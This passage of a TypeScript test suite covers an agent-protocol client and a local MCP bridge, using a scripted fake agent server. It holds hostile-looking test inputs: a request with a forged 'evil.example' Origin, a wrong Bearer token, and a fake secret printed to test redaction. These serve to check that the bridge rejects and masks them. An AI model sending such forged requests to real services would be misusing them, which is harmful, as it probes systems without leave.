import { spawn } from "node:child_process";
import { chmod, mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { createRestrictedWorkspaceOps } from "@pressmake/core";
import { extractAcpPlanAndQuestionnaire } from "./acp/acp-session.js";
import {
  ExternalCliSnapshotSchema,
  type CodingRunRequest,
  type ExecutionPlanProposal,
  type RuntimeEvent,
  type SessionSnapshot,
} from "@pressmake/protocol";
import {
  ANTIGRAVITY_ACP_PROFILE,
  AcpCodingSession,
  AcpJsonRpcClient,
  AcpToolCorrelator,
  ClaudeCodeCodingSession,
  CodexCodingSession,
  HostMcpBridge,
  PiCodingSession,
  buildAcpChildEnv,
  encodePngRgba,
  extractAcpExecuteCommand,
  extractAcpModels,
  extractPortableTranscript,
  isAcpExecuteCommandAllowed,
  matchBridgedMcpTool,
  normalizeAcpToolInput,
  probeAcpAgentStatus,
  resolveAcpIdleTimeoutMs,
  resolveMediaCapabilitiesStatus,
} from "./index.js";

const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function makeTinyPngDataUrl(): string {
  const buf = encodePngRgba({
    width: 4,
    height: 4,
    rgba: new Uint8Array(4 * 4 * 4).fill(180),
  });
  return `data:image/png;base64,${buf.toString("base64")}`;
}

function makeRunRequest(
  workspaceDir: string,
  overrides?: Partial<CodingRunRequest>,
): CodingRunRequest {
  const ts = new Date().toISOString();
  return {
    attemptId: "att-acp-1",
    workspaceDir,
    userPrompt: "Polish jump feel",
    systemPrompt: "Press Make test system prompt",
    mode: "execute",
    command: {
      commandId: "cmd-acp-1",
      kind: "edit",
      projectId: "proj-acp",
      expectedCasVersion: 1,
      expectedRevision: 1,
      workerEpoch: 1,
      createdAt: ts,
      expiresAt: "2099-01-01T00:00:00.000Z",
      prompt: "Polish jump feel",
    },
    ...overrides,
  };
}

/**
 * Reusable fake ACP v1 server script supporting configurable scenarios via FAKE_ACP_SCENARIO:
 * - "execute-http": advertises http MCP + fork + images, calls bridged MCP tool twice via HTTP,
 *   writes workspace file, emits thought/text/tool_call/usage_update/promptResponse.usage
 * - "execute-stdio": advertises http: false, spawns the passed stdio relay command to call MCP tool
 * - "fork-fail": rejects `session/fork` with -32601 so client must fall back to `session/new`
 * - "plan-mcp": proposes plan with directorSpec via bridged `pressmake_propose_plan` and tests
 *   that native write permission request is rejected by host
 * - "plan-tag": emits `<pressmake_plan>` XML fallback containing `directorSpec`
 * - "text-probe": sends permission request (expects rejection) and returns clean JSON
 * - "cancel-hang": waits until `session/cancel` notification arrives, then resolves `cancelled`
 * - "auth-required": fails `session/new` with -32000 Auth required
 * - "incompatible": `acp --help` omits `--process-per-session`
 */
const FAKE_ACP_SERVER_SCRIPT = `
import { spawn } from "node:child_process";
import { writeFileSync, readFileSync } from "node:fs";
import path from "node:path";

const args = process.argv.slice(2);
const scenario = process.env.FAKE_ACP_SCENARIO || "execute-http";
const logFile = process.env.FAKE_ACP_LOG || "";

function logRecord(entry) {
  if (!logFile) return;
  try {
    const prev = (() => { try { return JSON.parse(readFileSync(logFile, "utf8")); } catch { return []; } })();
    prev.push(entry);
    writeFileSync(logFile, JSON.stringify(prev, null, 2));
  } catch {}
}

if (args.includes("--version")) {
  process.stdout.write("1.5.24\\n");
  process.exit(0);
}
if (args.includes("--help")) {
  if (scenario === "incompatible") {
    process.stdout.write("Usage: agy acp\\n  --sandbox\\n");
  } else {
    process.stdout.write("Usage: agy acp\\n  --process-per-session\\n  --include-default-customizations\\n  --gemini-dir\\n  --sandbox\\n  --add-dir\\n");
  }
  process.exit(0);
}
if (args[0] === "usage") {
  process.stdout.write(JSON.stringify({
    command: {
      data: {
        groups: [
          {
            name: "Gemini 4",
            buckets: [{ id: "g4-5h", name: "5h", window: "5h", remaining_fraction: 0.92 }],
          },
        ],
      },
    },
  }) + "\\n");
  process.exit(0);
}

logRecord({
  event: "spawn",
  args,
  envKeys: Object.keys(process.env).sort(),
  noProxy: process.env.NO_PROXY || process.env.no_proxy || "",
});

function send(msg) {
  process.stdout.write(JSON.stringify(msg) + "\\n");
}

let nextClientReqId = 9000;
const pendingClientReqs = new Map();
function askClient(method, params) {
  return new Promise((resolve, reject) => {
    const id = nextClientReqId++;
    pendingClientReqs.set(id, { resolve, reject });
    send({ jsonrpc: "2.0", id, method, params });
  });
}

async function callHttpMcp(serverCfg, method, params) {
  const headers = { "Content-Type": "application/json" };
  for (const h of serverCfg.headers || []) headers[h.name] = h.value;
  const res = await fetch(serverCfg.url, {
    method: "POST",
    headers,
    body: JSON.stringify({ jsonrpc: "2.0", id: Math.floor(Math.random() * 100000), method, params }),
  });
  return await res.json();
}

async function callStdioMcp(serverCfg, calls) {
  const childEnv = { ...process.env };
  for (const kv of serverCfg.env || []) childEnv[kv.name] = kv.value;
  const child = spawn(serverCfg.command, serverCfg.args || [], {
    env: childEnv,
    stdio: ["pipe", "pipe", "pipe"],
  });
  let buf = "";
  const responses = [];
  const waiters = new Map();
  child.stdout.on("data", (chunk) => {
    buf += chunk.toString("utf8");
    let nl;
    while ((nl = buf.indexOf("\\n")) !== -1) {
      const line = buf.slice(0, nl).trim();
      buf = buf.slice(nl + 1);
      if (!line) continue;
      const msg = JSON.parse(line);
      responses.push(msg);
      const w = waiters.get(msg.id);
      if (w) { waiters.delete(msg.id); w(msg); }
    }
  });
  const rpc = (id, method, params) => new Promise((resolve) => {
    waiters.set(id, resolve);
    child.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\\n");
  });
  const initRes = await rpc(1, "initialize", { protocolVersion: "2025-03-26", clientInfo: { name: "fake-acp", version: "1.0" }, capabilities: {} });
  const results = [initRes];
  let idx = 2;
  for (const c of calls) {
    results.push(await rpc(idx++, c.method, c.params));
  }
  child.stdin.end();
  await new Promise((r) => child.once("exit", r));
  return results;
}

const sessions = new Map();
let activeCancelResolve = null;

function buildSessionMeta() {
  return {
    models: {
      currentModelId: "gemini-4-neon",
      availableModels: [
        { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
        { modelId: "gemini-4-neon-low", name: "Gemini 4 Neon (Low)" },
        { modelId: "gemini-4-neon-medium", name: "Gemini 4 Neon (Medium)" },
        { modelId: "gemini-4-neon-high", name: "Gemini 4 Neon (High)" },
        { modelId: "gemini-4-neon-xhigh", name: "Gemini 4 Neon (XHigh)" },
        { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
        { modelId: "claude-opus-5-5-low", name: "Claude Opus 5.5 (Low)" },
        { modelId: "claude-opus-5-5-medium", name: "Claude Opus 5.5 (Medium)" },
        { modelId: "claude-opus-5-5-high", name: "Claude Opus 5.5 (High)" },
        { modelId: "gemini-pro-orchestrator-neon", name: "Gemini Pro Orchestrator" },
      ],
    },
    configOptions: [
      {
        id: "model",
        category: "model",
        currentValue: "gemini-4-neon",
        options: [
          { value: "gemini-4-neon", name: "Gemini 4 Neon" },
          { value: "claude-opus-5-5", name: "Claude Opus 5.5" },
          { value: "gemini-pro-orchestrator-neon", name: "Gemini Pro Orchestrator" },
        ],
      },
      {
        id: "thought_level",
        category: "thought_level",
        currentValue: "high",
        options: [
          { value: "low", name: "Low" },
          { value: "medium", name: "Medium" },
          { value: "high", name: "High" },
          { value: "xhigh", name: "XHigh" },
        ],
      },
      {
        id: "mode",
        category: "mode",
        currentValue: "auto",
        options: [
          { value: "auto", name: "Auto" },
          { value: "accept-edits", name: "Accept Edits" },
          { value: "plan", name: "Plan" },
          { value: "default", name: "Default" },
        ],
      },
    ],
    _meta: {
      antigravity: {
        tier: { name: "Google AI Ultra" },
      },
    },
  };
}

let inBuf = "";
process.stdin.on("data", (chunk) => {
  inBuf += chunk.toString("utf8");
  let nl;
  while ((nl = inBuf.indexOf("\\n")) !== -1) {
    const raw = inBuf.slice(0, nl).trim();
    inBuf = inBuf.slice(nl + 1);
    if (!raw) continue;
    const msg = JSON.parse(raw);
    if (msg.id !== undefined && !msg.method) {
      const p = pendingClientReqs.get(msg.id);
      if (p) {
        pendingClientReqs.delete(msg.id);
        if (msg.error) p.reject(new Error(msg.error.message || "client error"));
        else p.resolve(msg.result);
      }
      continue;
    }
    void handleMessage(msg);
  }
});

async function handleMessage(msg) {
  const { id, method, params } = msg;
  logRecord({ event: "rpc", method, params });

  if (method === "initialize") {
    send({
      jsonrpc: "2.0",
      id,
      result: {
        protocolVersion: 1,
        agentInfo: { name: "antigravity", version: "1.5.24" },
        agentCapabilities: {
          promptCapabilities: { image: true },
          mcpCapabilities: { http: scenario !== "execute-stdio", sse: false },
          sessionCapabilities: { fork: {}, close: {}, delete: {} },
          _meta: {
            antigravity: {
              systemPrompt: { append: true },
            },
          },
        },
      },
    });
    return;
  }

  if (method === "session/new") {
    if (scenario === "auth-required") {
      send({ jsonrpc: "2.0", id, error: { code: -32000, message: "Authentication required" } });
      return;
    }
    const sid = "sess-" + Math.random().toString(36).slice(2, 8);
    sessions.set(sid, { cwd: params.cwd, mcpServers: params.mcpServers || [], meta: params._meta });
    send({ jsonrpc: "2.0", id, result: { sessionId: sid, ...buildSessionMeta() } });
    return;
  }

  if (method === "session/fork") {
    if (scenario === "fork-fail") {
      send({ jsonrpc: "2.0", id, error: { code: -32601, message: "Fork not found" } });
      return;
    }
    const sid = "fork-" + Math.random().toString(36).slice(2, 8);
    sessions.set(sid, {
      cwd: params.cwd,
      mcpServers: params.mcpServers || [],
      parentSessionId: params.sessionId,
    });
    send({ jsonrpc: "2.0", id, result: { sessionId: sid, ...buildSessionMeta() } });
    return;
  }

  if (method === "session/set_config_option" || method === "session/set_mode") {
    send({ jsonrpc: "2.0", id, result: {} });
    return;
  }

  if (method === "session/cancel") {
    if (activeCancelResolve) {
      const r = activeCancelResolve;
      activeCancelResolve = null;
      r();
    }
    return;
  }

  if (method === "session/close" || method === "session/delete") {
    send({ jsonrpc: "2.0", id, result: {} });
    return;
  }

  if (method === "session/prompt") {
    const sess = sessions.get(params.sessionId);
    const mcp = sess?.mcpServers?.[0];

    if (scenario === "cancel-hang") {
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: params.sessionId,
          update: { sessionUpdate: "agent_thought_chunk", content: { type: "text", text: "Working on it..." } },
        },
      });
      await new Promise((resolve) => { activeCancelResolve = resolve; });
      send({ jsonrpc: "2.0", id, result: { stopReason: "cancelled" } });
      return;
    }

    if (scenario === "quiet-then-complete") {
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: params.sessionId,
          update: { sessionUpdate: "agent_thought_chunk", content: { type: "text", text: "Designing modules..." } },
        },
      });
      await new Promise((r) => setTimeout(r, 170));
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: params.sessionId,
          update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "Completed after quiet codegen." } },
        },
      });
      send({ jsonrpc: "2.0", id, result: { stopReason: "end_turn", usage: { inputTokens: 10, outputTokens: 20 } } });
      return;
    }

    if (scenario === "exit-with-lingering-pipe") {
      const sleeper = spawn(process.execPath, ["-e", "setTimeout(() => {}, 5000);"], {
        stdio: ["ignore", process.stdout, process.stderr],
      });
      sleeper.unref();
      process.stderr.write("fatal crash before close\\n");
      process.exit(1);
    }

    if (scenario === "text-probe") {
      const perm = await askClient("session/request_permission", {
        sessionId: params.sessionId,
        toolCall: { toolCallId: "tc-deny", title: "Run command", kind: "execute" },
        options: [
          { optionId: "allow_once", kind: "allow_once", name: "Allow" },
          { optionId: "reject_once", kind: "reject_once", name: "Reject" },
        ],
      });
      logRecord({ event: "text-perm", perm });
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: params.sessionId,
          update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: '{"ok":true,"mode":"text"}' } },
        },
      });
      send({ jsonrpc: "2.0", id, result: { stopReason: "end_turn", usage: { inputTokens: 12, outputTokens: 8 } } });
      return;
    }

    if (scenario === "plan-mcp") {
      // Attempt a native write permission (must be rejected in plan mode)
      const editPerm = await askClient("session/request_permission", {
        sessionId: params.sessionId,
        toolCall: { toolCallId: "tc-edit", title: "Edit file", kind: "edit", locations: [{ path: "src/main.ts" }] },
        options: [
          { optionId: "allow_once", kind: "allow_once", name: "Allow" },
          { optionId: "reject_once", kind: "reject_once", name: "Reject" },
        ],
      });
      logRecord({ event: "plan-edit-perm", editPerm });

      // Call bridged pressmake_plan (submit_plan) with directorSpec
      await callHttpMcp(mcp, "initialize", { protocolVersion: "2025-03-26", clientInfo: { name: "fake-acp", version: "1.0" }, capabilities: {} });
      const planRes = await callHttpMcp(mcp, "tools/call", {
        name: "pressmake_plan",
        arguments: {
          action: "submit_plan",
          title: "跳台手感升级方案",
          summary: "优化跳跃弧线与镜头跟随",
          directorSpec: {
            openingShot: "暖阳海岸起点与漂浮跳台",
            paletteAndLighting: "琥珀暖金与晴空蓝对比",
            landmarksAndLife: ["灯塔", "海鸥与拍岸浪花"],
            distinctSilhouettes: ["红围巾探险家剪影"],
            feelAndSecondaryMotion: "120ms 土狼时间与落地挤压",
            verificationChecklist: ["首帧无黑屏", "二段跳手感顺滑"],
          },
          steps: [{ id: "s1", title: "调整跳跃参数", detail: "增加土狼时间与缓冲输入" }],
        },
      });
      logRecord({ event: "plan-mcp-res", planRes });
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: params.sessionId,
          update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "已提交结构化实施计划。" } },
        },
      });
      send({ jsonrpc: "2.0", id, result: { stopReason: "end_turn", usage: { inputTokens: 30, outputTokens: 20 } } });
      return;
    }

    if (scenario === "plan-tag") {
      const xml = [
        "准备就绪：",
        "<pressmake_plan>",
        JSON.stringify({
          title: "XML 计划",
          summary: "保留 directorSpec",
          directorSpec: {
            openingShot: "霓虹雨夜屋顶",
            paletteAndLighting: "青紫霓虹与暖橙边缘光",
            landmarksAndLife: ["全息广告牌", "雨丝"],
            distinctSilhouettes: ["披风跑酷主角"],
            feelAndSecondaryMotion: "滑铲惯性与镜头倾斜",
            verificationChecklist: ["镜头跟随稳定"],
          },
          steps: [{ id: "s1", title: "第一步", detail: "修改关卡" }],
        }),
        "</pressmake_plan>",
      ].join("\\n");
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: params.sessionId,
          update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: xml } },
        },
      });
      send({ jsonrpc: "2.0", id, result: { stopReason: "end_turn", usage: { inputTokens: 15, outputTokens: 25 } } });
      return;
    }

    // execute-http, execute-stdio, or fork-fail
    send({
      jsonrpc: "2.0",
      method: "session/update",
      params: {
        sessionId: params.sessionId,
        update: { sessionUpdate: "agent_thought_chunk", content: { type: "text", text: "Checking workspace..." } },
      },
    });

    // Native read tool card
    send({
      jsonrpc: "2.0",
      method: "session/update",
      params: {
        sessionId: params.sessionId,
        update: { sessionUpdate: "tool_call", toolCallId: "native-1", title: "Read src/game.ts", kind: "read", status: "in_progress", locations: [{ path: "src/game.ts" }] },
      },
    });
    send({
      jsonrpc: "2.0",
      method: "session/update",
      params: {
        sessionId: params.sessionId,
        update: { sessionUpdate: "tool_call_update", toolCallId: "native-1", status: "completed", rawOutput: "ok" },
      },
    });

    if (scenario === "execute-stdio" && mcp && !mcp.type) {
      const stdioRes = await callStdioMcp(mcp, [
        { method: "tools/list", params: {} },
        { method: "tools/call", params: { name: "pressmake_verify", arguments: { action: "playtest_candidate" } } },
      ]);
      logRecord({ event: "stdio-mcp-res", stdioRes });
    } else if (mcp && mcp.type === "http") {
      await callHttpMcp(mcp, "initialize", { protocolVersion: "2025-03-26", clientInfo: { name: "fake-acp", version: "1.0" }, capabilities: {} });
      // Emit eager ACP wrapper tool_call (must be deduplicated against HostMcpBridge)
      for (let i = 1; i <= 2; i++) {
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: params.sessionId,
            update: {
              sessionUpdate: "tool_call",
              toolCallId: "bridged-" + i,
              title: "Run mcp_pressmake_pressmake_verify",
              kind: "other",
              status: "in_progress",
              rawInput: { action: "playtest_candidate", toolSummary: "Verify game build" },
            },
          },
        });
        const verifyRes = await callHttpMcp(mcp, "tools/call", {
          name: "pressmake_verify",
          arguments: { action: "playtest_candidate" },
        });
        logRecord({ event: "http-mcp-res-" + i, verifyRes });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: params.sessionId,
            update: { sessionUpdate: "tool_call_update", toolCallId: "bridged-" + i, status: "completed" },
          },
        });
      }
    }

    // Write a workspace artifact to prove execution happened in target cwd
    writeFileSync(path.join(sess.cwd, "acp-touched.txt"), "touched:" + params.sessionId + "\\n");

    // Emit context window usage_update (distinct from turn usage!)
    send({
      jsonrpc: "2.0",
      method: "session/update",
      params: {
        sessionId: params.sessionId,
        update: { sessionUpdate: "usage_update", used: 4200, size: 200000 },
      },
    });
    send({
      jsonrpc: "2.0",
      method: "session/update",
      params: {
        sessionId: params.sessionId,
        update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: "Done via " + scenario } },
      },
    });
    send({
      jsonrpc: "2.0",
      id,
      result: { stopReason: "end_turn", usage: { inputTokens: 120, outputTokens: 45 } },
    });
    return;
  }

  send({ jsonrpc: "2.0", id, error: { code: -32601, message: "Method not found: " + method } });
}
`;

async function createFakeAcpExecutable(dir: string): Promise<{ scriptPath: string; binPath: string }> {
  const scriptPath = path.join(dir, "fake-acp.mjs");
  await writeFile(scriptPath, FAKE_ACP_SERVER_SCRIPT, "utf8");
  const binPath = path.join(dir, process.platform === "win32" ? "agy.cmd" : "agy");
  if (process.platform === "win32") {
    await writeFile(binPath, `@echo off\r\n"${process.execPath}" "%~dp0\\fake-acp.mjs" %*\r\n`, "utf8");
  } else {
    await writeFile(binPath, `#!/bin/sh\nexec "${process.execPath}" "${scriptPath}" "$@"\n`, "utf8");
    await chmod(binPath, 0o755);
  }
  return { scriptPath, binPath };
}

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await rm(dir, { recursive: true, force: true }).catch(() => {});
  }
});

describe("ACP JsonRpcClient framing & lifecycle", () => {
  it("handles split UTF-8, coalesced CRLF frames, malformed lines, interleaved server requests, and single settlement on crash", async () => {
    const dir = await makeTempDir("pressmake-acp-rpc-");
    const serverScript = path.join(dir, "rpc-edge.mjs");
    await writeFile(
      serverScript,
      `
      let buf = "";
      process.stdin.on("data", (c) => {
        buf += c.toString("utf8");
        let i;
        while ((i = buf.indexOf("\\n")) !== -1) {
          const line = buf.slice(0, i).trim();
          buf = buf.slice(i + 1);
          if (!line) continue;
          const msg = JSON.parse(line);
          if (msg.method === "edge") {
            // 1. Malformed non-JSON stdout line
            process.stdout.write("not json debug line\\r\\n");
            // 2. Interleaved server request
            process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: 77, method: "host/ping", params: { v: 1 } }) + "\\r\\n");
            // 3. Split multi-byte UTF-8 ("你好世界") + coalesced second notification in one write
            const okFrame = Buffer.from(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { text: "你好世界🚀" } }) + "\\r\\n", "utf8");
            const splitAt = okFrame.indexOf(Buffer.from("你", "utf8")) + 1;
            process.stdout.write(okFrame.subarray(0, splitAt));
            setTimeout(() => {
              const notif = Buffer.from(JSON.stringify({ jsonrpc: "2.0", method: "notify/done", params: { ok: true } }) + "\\n", "utf8");
              process.stdout.write(Buffer.concat([okFrame.subarray(splitAt), notif]));
            }, 15);
          } else if (msg.method === "crash") {
            process.stderr.write("fatal Bearer secret-token-xyz-99999\\n");
            process.exit(1);
          }
        }
      });
      `,
      "utf8",
    );

    const notifications: Array<{ method: string; params: Record<string, unknown> }> = [];
    const serverReqs: string[] = [];
    const client = new AcpJsonRpcClient({
      command: process.execPath,
      args: [serverScript],
      cwd: dir,
      env: buildAcpChildEnv(ANTIGRAVITY_ACP_PROFILE),
      label: "edge-rpc",
      handlers: {
        onNotification: (method, params) => notifications.push({ method, params }),
        onServerRequest: async (method) => {
          serverReqs.push(method);
          return { pong: true };
        },
      },
    });

    try {
      const res = await client.request<{ text: string }>("edge", {}, 5_000);
      expect(res.text).toBe("你好世界🚀");
      expect(serverReqs).toEqual(["host/ping"]);
      // Wait a tick for coalesced notification
      await new Promise((r) => setTimeout(r, 30));
      expect(notifications.some((n) => n.method === "notify/done")).toBe(true);

      await expect(client.request("crash", {}, 5_000)).rejects.toThrow(/\[REDACTED_SECRET\]|exited/i);
    } finally {
      await client.stop();
    }
  });
});

describe("HostMcpBridge security, Plan Mode gating & stdio-to-HTTP relay", () => {
  it("stops an ACP child even when a server-request handler remains pending", async () => {
    const dir = await makeTempDir("pressmake-acp-pending-permission-");
    let handlerStarted!: () => void;
    const entered = new Promise<void>((resolve) => { handlerStarted = resolve; });
    let release!: () => void;
    const blocked = new Promise<void>((resolve) => { release = resolve; });
    const client = new AcpJsonRpcClient({
      command: process.execPath, cwd: dir, env: {}, label: "pending permission fixture",
      args: ["-e", `process.stdin.once('data', () => console.log(JSON.stringify({jsonrpc:'2.0',id:41,method:'session/request_permission',params:{}}))); process.stdin.resume();`],
      handlers: { onServerRequest: async () => { handlerStarted(); await blocked; return {}; } },
    });
    const rejected = expect(client.request("fixture", {}, 5_000)).rejects.toThrow(/connection stopped/);
    try {
      await entered;
      await client.stop();
      await rejected;
      expect(client.running).toBe(false);
    } finally {
      release();
      await client.stop();
    }
  });

  it("keeps oversized structured tool results valid JSON", async () => {
    const dir = await makeTempDir("pressmake-mcp-json-boundary-");
    const ops = createRestrictedWorkspaceOps(dir);
    await ops.writeText("src/config.json", JSON.stringify({ payload: "x".repeat(550_000) }));
    const bridge = await HostMcpBridge.start({ workspaceDir: dir, ops, mode: "execute", toolSurface: "unified", writeConfigFile: false });
    try {
      const response = await fetch(bridge.url, {
        method: "POST",
        headers: { "Content-Type": "application/json", Authorization: `Bearer ${bridge.authToken}` },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name: "pressmake_context", arguments: { action: "stage_context" } } }),
      });
      const body = await response.json() as { result: { content: Array<{ text: string }> } };
      expect(JSON.parse(body.result.content[0]!.text)).toMatchObject({ truncated: true });
      expect(body.result.content[0]!.text.length).toBeLessThanOrEqual(512 * 1024);
    } finally {
      await bridge.close();
    }
  });

  it("enforces Bearer auth, loopback Host/Origin, /.well-known 404, action-level Plan Mode gate, and forwards stdio relay calls", async () => {
    const dir = await makeTempDir("pressmake-mcp-bridge-");
    const ops = createRestrictedWorkspaceOps(dir);
    let verifyCalls = 0;

    const bridge = await HostMcpBridge.start({
      workspaceDir: dir,
      ops,
      mode: "plan",
      toolSurface: "unified",
      writeConfigFile: false,
      callbacks: {
        libraryRoots: [dir],
        generateImage: async () => ({
          bytesBase64: "",
          mediaType: "image/png",
          provider: "mock",
          model: "mock",
        }),
        playtestCandidate: async () => {
          verifyCalls++;
          return {
            ok: true,
            promotable: true,
            passedCount: 2,
            totalCount: 2,
            failedAssertions: [],
            consoleErrors: [],
            summary: "verified ok",
            screenshotDataUrls: [makeTinyPngDataUrl()],
          };
        },
      },
    });

    try {
      // 1. Wrong Bearer token -> 401
      const unauth = await fetch(bridge.url, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: "Bearer wrong-token",
        },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list", params: {} }),
      });
      expect(unauth.status).toBe(401);

      // 2. Non-loopback Origin -> 403
      const badOrigin = await fetch(bridge.url, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: `Bearer ${bridge.authToken}`,
          Origin: "https://evil.example",
        },
        body: JSON.stringify({ jsonrpc: "2.0", id: 2, method: "tools/list", params: {} }),
      });
      expect(badOrigin.status).toBe(403);

      // 3. GET /.well-known/* returns 404 cleanly without OAuth WWW-Authenticate challenge
      const wellKnown = await fetch(`http://127.0.0.1:${bridge.port}/.well-known/oauth-protected-resource`);
      expect(wellKnown.status).toBe(404);
      expect(wellKnown.headers.get("www-authenticate")).toBeNull();

      // 4. Plan Mode action-level gating: read-only `library_search` succeeds, mutating `generate_image` blocked
      const listRes = (await (
        await fetch(bridge.url, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            Authorization: `Bearer ${bridge.authToken}`,
          },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 3,
            method: "tools/call",
            params: { name: "pressmake_asset", arguments: { action: "library_search", query: "hero" } },
          }),
        })
      ).json()) as { result?: { isError?: boolean; content?: Array<{ text?: string }> } };
      expect(listRes.result?.isError).toBe(false);
      expect(listRes.result?.content?.[0]?.text).toBeTruthy();

      const writeRes = (await (
        await fetch(bridge.url, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            Authorization: `Bearer ${bridge.authToken}`,
          },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 4,
            method: "tools/call",
            params: {
              name: "pressmake_asset",
              arguments: { action: "generate_image", prompt: "castle", outputPath: "assets/c.png" },
            },
          }),
        })
      ).json()) as { result?: { isError?: boolean; content?: Array<{ text?: string }> } };
      expect(writeRes.result?.isError).toBe(true);
      expect(writeRes.result?.content?.[0]?.text).toMatch(/not permitted|blocked/i);

      // 5. Stdio-to-HTTP relay end-to-end forwarding
      const relayCfg = bridge.toAcpStdioRelayConfig();
      const childEnv: NodeJS.ProcessEnv = { ...process.env };
      for (const kv of relayCfg.env) childEnv[kv.name] = kv.value;
      const relay = spawn(relayCfg.command, relayCfg.args, {
        env: childEnv,
        stdio: ["pipe", "pipe", "pipe"],
      });
      const responses: Array<Record<string, unknown>> = [];
      let buf = "";
      relay.stdout.on("data", (chunk: Buffer) => {
        buf += chunk.toString("utf8");
        let nl: number;
        while ((nl = buf.indexOf("\n")) !== -1) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (line) responses.push(JSON.parse(line) as Record<string, unknown>);
        }
      });
      relay.stdin.write(
        `${JSON.stringify({
          jsonrpc: "2.0",
          id: 10,
          method: "initialize",
          params: { protocolVersion: "2025-03-26", clientInfo: { name: "test", version: "1.0" }, capabilities: {} },
        })}\n`,
      );
      relay.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", id: 11, method: "tools/list", params: {} })}\n`);
      await new Promise<void>((resolve) => {
        const timer = setInterval(() => {
          if (responses.length >= 2) {
            clearInterval(timer);
            resolve();
          }
        }, 15);
      });
      relay.stdin.end();
      await new Promise<void>((resolve) => relay.once("exit", () => resolve()));

      expect(responses.find((r) => r.id === 10)).toMatchObject({
        id: 10,
        result: { serverInfo: { name: "pressmake-host" } },
      });
      const toolsList = responses.find((r) => r.id === 11) as { result?: { tools?: Array<{ name: string }> } };
      expect(toolsList.result?.tools?.map((t) => t.name)).toContain("pressmake_asset");

      // 6. Revoked dispatch blocks subsequent tools/call cleanly with JSON-RPC -32001
      bridge.revokeDispatch();
      const revoked = (await (
        await fetch(bridge.url, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            Authorization: `Bearer ${bridge.authToken}`,
          },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 12,
            method: "tools/call",
            params: { name: "pressmake_asset", arguments: { action: "library_search" } },
          }),
        })
      ).json()) as { error?: { code?: number } };
      expect(revoked.error?.code).toBe(-32001);
      expect(verifyCalls).toBe(0);
    } finally {
      await bridge.close();
    }
  });
});

describe("ACP capabilities, tool correlation & discovery", () => {
  it("extracts per-model reasoning efforts accurately and correlates eager/lazy MCP vs native tools", () => {
    const models = extractAcpModels({
      models: {
        currentModelId: "gemini-4-neon",
        availableModels: [
          { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
          { modelId: "gemini-4-neon-low", name: "Gemini 4 Neon (Low)" },
          { modelId: "gemini-4-neon-medium", name: "Gemini 4 Neon (Medium)" },
          { modelId: "gemini-4-neon-high", name: "Gemini 4 Neon (High)" },
          { modelId: "gemini-4-neon-xhigh", name: "Gemini 4 Neon (XHigh)" },
          { modelId: "claude-opus-5-5", name: "Claude Opus 5.5" },
          { modelId: "claude-opus-5-5-low", name: "Claude Opus 5.5 (Low)" },
          { modelId: "claude-opus-5-5-medium", name: "Claude Opus 5.5 (Medium)" },
          { modelId: "claude-opus-5-5-high", name: "Claude Opus 5.5 (High)" },
          { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator" },
        ],
      },
      configOptions: [
        {
          id: "model",
          category: "model",
          currentValue: "gemini-4-neon",
          options: [
            { value: "gemini-4-neon", name: "Gemini 4 Neon" },
            { value: "claude-opus-5-5", name: "Claude Opus 5.5" },
            { value: "gemini-pro-orchestrator-neon", name: "Orchestrator" },
          ],
        },
        {
          id: "thought_level",
          category: "thought_level",
          currentValue: "high",
          options: [
            { value: "low", name: "Low" },
            { value: "medium", name: "Medium" },
            { value: "high", name: "High" },
            { value: "xhigh", name: "XHigh" },
          ],
        },
      ],
    });
    expect(models).toEqual([
      { id: "gemini-4-neon", displayName: "Gemini 4 Neon", reasoningEfforts: ["low", "medium", "high", "xhigh"] },
      { id: "claude-opus-5-5", displayName: "Claude Opus 5.5", reasoningEfforts: ["low", "medium", "high"] },
      { id: "gemini-pro-orchestrator-neon", displayName: "Orchestrator", reasoningEfforts: [] },
    ]);

    expect(normalizeAcpToolInput({ action: "verify", toolSummary: "Check game" })).toEqual({ action: "verify" });

    const advertised = new Set(["pressmake_verify", "pressmake_asset"]);
    expect(
      matchBridgedMcpTool(
        { title: "Run mcp_pressmake_pressmake_verify", rawInput: { action: "verify", toolSummary: "Run verify" } },
        advertised,
      ),
    ).toEqual({
      serverName: "pressmake",
      toolName: "pressmake_verify",
